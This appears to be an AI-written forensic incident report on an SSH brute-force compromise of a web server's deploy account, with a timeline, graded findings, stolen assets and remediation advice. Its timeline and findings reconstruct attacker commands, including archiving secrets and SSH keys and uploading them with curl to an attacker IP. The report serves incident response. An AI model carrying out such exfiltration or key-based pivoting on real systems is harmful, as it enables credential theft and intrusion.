All findings accepted. Here is the incident report.

---

## Incident Report — web01 (Ubuntu 22.04 LTS)

### Summary

The `deploy` service account on web01 was compromised via SSH password brute force on **April 13 at 02:13 UTC**. The attacker exfiltrated application secrets and SSH keys, attempted lateral movement to an internal host, and left within 24 minutes. No persistence was installed.

---

### Timeline of Events

| Time (Apr 13) | Event |
|---|---|
| 02:11:00 | Brute force begins — 46 failed SSH password attempts against `deploy` from `198.51.100.147`, one every 3 seconds |
| 02:13:15 | Last failed attempt |
| 02:13:22 | **Successful password login** as `deploy` from `198.51.100.147` (auth.log line 271) |
| ~02:14–02:20 | Recon: `id`, `uname -a`, `cat /etc/passwd`, browsed `/var/www/shop` |
| ~02:20–02:30 | **Data exfiltration**: archived `/var/www/shop/.env`, `/var/www/shop/config`, and `/home/deploy/.ssh` into `/tmp/.c.tgz`, uploaded via `curl -T` to `http://198.51.100.147:8000/u`, then deleted the archive |
| ~02:30–02:35 | **Lateral movement attempt**: SSH'd to internal host `10.20.0.31` as `deploy` using `~/.ssh/id_ed25519`, ran `hostname; id` |
| 02:37:42 | Session closed |

---

### Findings

#### 1. Initial Access — SSH Brute Force (CONFIRMED)
- **46 failed password attempts** from `198.51.100.147` targeting `deploy`, then a successful login 7 seconds later.
- The attack was automated: attempts arrived at exact 3-second intervals across rapidly changing source ports.
- **Confidence: HIGH** — directly observed in auth.log lines 225–271, independently verified.

#### 2. Data Exfiltration (INFERENCE — high confidence)
- The attacker archived three sensitive targets into a hidden file (`/tmp/.c.tgz`):
  - `/var/www/shop/.env` — likely contains database credentials, API keys, app secrets
  - `/var/www/shop/config` — application configuration
  - `/home/deploy/.ssh` — SSH private keys for the deploy account
- The archive was uploaded to the attacker's server at `http://198.51.100.147:8000/u` and then deleted.
- **Confidence: HIGH inference** — the commands are recorded in deploy's `.bash_history` (lines 19–21). The history file cannot be independently timestamped (no HISTTIMEFORMAT), but the commands appear between recon and exit, consistent with the single attacker session window.

#### 3. Lateral Movement Attempt (INFERENCE — moderate confidence)
- The attacker SSH'd to `10.20.0.31` (an internal host) as `deploy` using the ed25519 key, executing `hostname; id` to fingerprint the target.
- **Confidence: MODERATE inference** — recorded in bash_history line 23. We cannot confirm from this evidence whether the connection succeeded or what happened on the target. Host `10.20.0.31` does not appear in web01's auth.log (it was an outbound connection).

#### 4. No Persistence Installed (INFERENCE — high confidence)
- No cron jobs, systemd units, SSH authorized_keys changes, webshells, backdoor accounts, or modified init files were found.
- No new user accounts were created (auth.log user events are empty).
- **Confidence: HIGH inference** — the full persistence surface was scanned; however, evidence is limited to what's in this filesystem snapshot.

#### 5. No Privilege Escalation (INFERENCE — high confidence)
- All sudo activity in the log belongs to `alice` doing routine admin (apt-get update, reading nginx logs).
- `deploy` never used sudo during the compromise session.
- **Confidence: HIGH inference** — verified via auth.log sudo audit and independent check.

---

### What Was Likely Stolen

| Asset | Risk |
|---|---|
| `/var/www/shop/.env` | Database passwords, API keys, payment secrets — **treat all application secrets as compromised** |
| `/var/www/shop/config` | App configuration — may contain additional credentials |
| `/home/deploy/.ssh` (private keys) | deploy's SSH keys for this host and potentially others (the key was used to reach `10.20.0.31`) — **revoke immediately** |

---

### Recommendations

1. **Rotate all secrets** in `/var/www/shop/.env` and application configs immediately — database passwords, API keys, payment gateway tokens.
2. **Revoke and regenerate** deploy's SSH keys on all hosts. Check `10.20.0.31` for signs of compromise.
3. **Disable SSH password authentication** — all legitimate logins were via publickey; password auth was the attack surface.
4. **Implement fail2ban or similar** — 46 attempts over 2+ minutes should have triggered an IP ban.
5. **Investigate 10.20.0.31** — the attacker may have successfully pivoted. That host needs its own forensic review.
6. **Audit the `deploy` account** — a service account should not have an interactive shell or password-based SSH access.